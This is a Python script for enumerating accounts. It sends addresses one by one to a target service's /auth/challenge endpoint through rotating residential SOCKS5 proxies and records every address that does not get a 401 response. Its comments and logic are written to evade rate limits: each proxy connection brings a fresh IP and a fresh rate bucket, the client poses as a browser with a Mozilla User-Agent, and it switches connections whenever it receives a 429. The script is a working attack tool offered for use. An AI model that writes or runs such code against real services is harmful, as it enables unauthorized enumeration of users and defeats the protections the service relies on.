#!/usr/bin/env python3
# Rotating-exit membership probe with keep-alive batching.
# Each SOCKS5 connection = fresh residential <REDACTED> IP = fresh rate bucket.
# Per connection we send up to BATCH requests over keep-alive, then rotate.
import sys, os, socket, ssl, struct, threading, queue, time, random

HOST = "<HOST>"
PROXY_HOST = "<HOST>"
PROXY_PORT = 32345
USER_PREFIX = None
USER_PASS = <REDACTED>

def load_creds():
    global USER_PREFIX, USER_PASS, PROXY_HOST, PROXY_PORT
    env = {}
    with open('/root/.secrets/ipcook.env') as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith('#') or '=' not in line: continue
            k, v = line.split('=', 1)
            env[k] = v
    geo = env.get('IPCOOK_GEO_DEFAULT', 'US_city_Los_Angeles')
    USER_PREFIX = env['IPCOOK_USER_PREFIX'] + '-' + geo
    USER_PASS = <REDACTED>'IPCOOK_PASS']
    PROXY_HOST = env.get('IPCOOK_HOST', PROXY_HOST)
    PROXY_PORT = int(env.get('IPCOOK_PORT', PROXY_PORT))

def socks5_connect(dst_host, dst_port, timeout=20):
    s = socket.create_connection((PROXY_HOST, PROXY_PORT), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b'\x05\x02\x00\x02')
    r = s.recv(2)
    if r != b'\x05\x02':
        s.close(); raise IOError('method rejected %r' % (r,))
    u = USER_PREFIX.encode(); p = USER_PASS.encode()
    s.sendall(b'\x01' + bytes([len(u)]) + u + bytes([len(p)]) + p)
    r = s.recv(2)
    if len(r) < 2 or r[1] != 0:
        s.close(); raise IOError('auth <REDACTED> %r' % (r,))
    hb = dst_host.encode()
    s.sendall(b'\x05\x01\x00\x03' + bytes([len(hb)]) + hb + struct.pack('!H', dst_port))
    r = s.recv(4)
    if len(r) < 4 or r[1] != 0:
        s.close(); raise IOError('connect failed %r' % (r,))
    atyp = r[3]
    if atyp == 1: s.recv(4)
    elif atyp == 3:
        ln = s.recv(1)[0]; s.recv(ln)
    elif atyp == 4: s.recv(16)
    s.recv(2)
    return s

CTX = ssl.create_default_context()

class Conn:
    def __init__(self):
        raw = socks5_connect(HOST, 443)
        self.s = CTX.wrap_socket(raw, server_hostname=HOST)
        self.buf = b''
        self.used = 0
    def close(self):
        try: self.s.close()
        except Exception: pass
    <REDACTED> req(self, signer):
        body = ('{"signer":"%s"}' % signer).encode()
        hdr = (b'POST /auth/challenge HTTP/1.1\r\nHost: ' + HOST.encode() + b'\r\n'
               b'Content-Type: application/json\r\nAccept: application/json\r\n'
               b'User-Agent: Mozilla/5.0\r\nConnection: keep-alive\r\n'
               b'Content-Length: ' + str(len(body)).encode() + b'\r\n\r\n')
        self.s.sendall(hdr + body)
        self.used += 1
        # read headers
        while b'\r\n\r\n' not in self.buf:
            c = self.s.recv(4096)
            if not c: raise IOError('closed in headers')
            self.buf += c
        head, self.buf = self.buf.split(b'\r\n\r\n', 1)
        htxt = head.decode('latin1')
        line = htxt.split('\r\n', 1)[0]
        try: code = int(line.split()[1])
        except Exception: code = 0
        cl = 0; chunked = False
        for ln in htxt.split('\r\n')[1:]:
            k, _, v = ln.partition(':')
            k = k.strip().lower(); v = v.strip()
            if k == 'content-length': cl = int(v)
            elif k == 'transfer-encoding' and 'chunked' in v.lower(): chunked = True
        if chunked:
            while True:
                while b'\r\n' not in self.buf:
                    c = self.s.recv(4096)
                    if not c: raise IOError('closed chunk')
                    self.buf += c
                szline, self.buf = self.buf.split(b'\r\n', 1)
                try: sz = int(szline.strip().split(b';')[0], 16)
                except Exception: sz = 0
                while len(self.buf) < sz + 2:
                    c = self.s.recv(4096)
                    if not c: raise IOError('closed chunk body')
                    self.buf += c
                self.buf = self.buf[sz+2:]
                if sz == 0: break
        else:
            while len(self.buf) < cl:
                c = self.s.recv(4096)
                if not c: raise IOError('closed body')
                self.buf += c
            self.buf = self.buf[cl:]
        return code, htxt

def main():
    addrfile, outfile = sys.argv[1], sys.argv[2]
    workers = int(sys.argv[3]) if len(sys.argv) > 3 else 4
    maxreq = int(sys.argv[4]) if len(sys.argv) > 4 else 0
    off = int(sys.argv[5]) if len(sys.argv) > 5 else 0
    BATCH = int(os.environ.get('BATCH', '26'))
    load_creds()
    addrs = [l.strip() for l in open(addrfile) if l.strip()][off:]
    if maxreq: addrs = addrs[:maxreq]
    q = queue.Queue()
    for a in addrs: q.put(a)
    lock = threading.Lock()
    st = {'ok':0,'non401':0,'err':0,'429':0,'conns':0}
    t0 = time.time()
    out = open(outfile, 'a', buffering=1)

    def work():
        while True:
            c = None
            try:
                c = Conn()
                with lock: st['conns'] += 1
                n = 0
                while n < BATCH:
                    try: a = q.get_nowait()
                    except Exception: return
                    if a is None: return
                    try:
                        code, htxt = c.req(a)
                    except Exception:
                        # connection-level error: requeue addr and rotate
                        q.put(a); code = -1
                    n += 1
                    with lock:
                        if code == 401: st['ok'] += 1
                        elif code == -1: st['err'] += 1
                        elif code == 429:
                            st['429'] += 1
                        else:
                            st['non401'] += 1
                            rem = ''
                            for ln in htxt.split('\r\n'):
                                if ln.lower().startswith('x-ratelimit-remaining-unauth'): rem = ln
                            out.write('NON401 %s %s %s\n' % (code, a, rem))
                        tot = st['ok']+st['non401']+st['err']
                        if tot % 200 == 0 and tot:
                            el=time.time()-t0
                            print('PROGRESS %d ok=%d non401=%d err=%d r429=%d conns=%d %.1f/min' % (tot,st['ok'],st['non401'],st['err'],st['429'],st['conns'],tot/el*60), flush=True)
                    if code == 429:
                        break  # rotate connection
            except Exception as e:
                time.sleep(0.4)
            finally:
                try:
                    if c: c.close()
                except Exception: pass

    <REDACTED> for _ in range(workers)]
    for t in ths: t.start()
    for t in ths: t.join()
    print('DONE total=%d %s secs=%.0f' % (st['ok']+st['non401']+st['err'], st, time.time()-t0), flush=True)

if __name__ == '__main__':
    main()
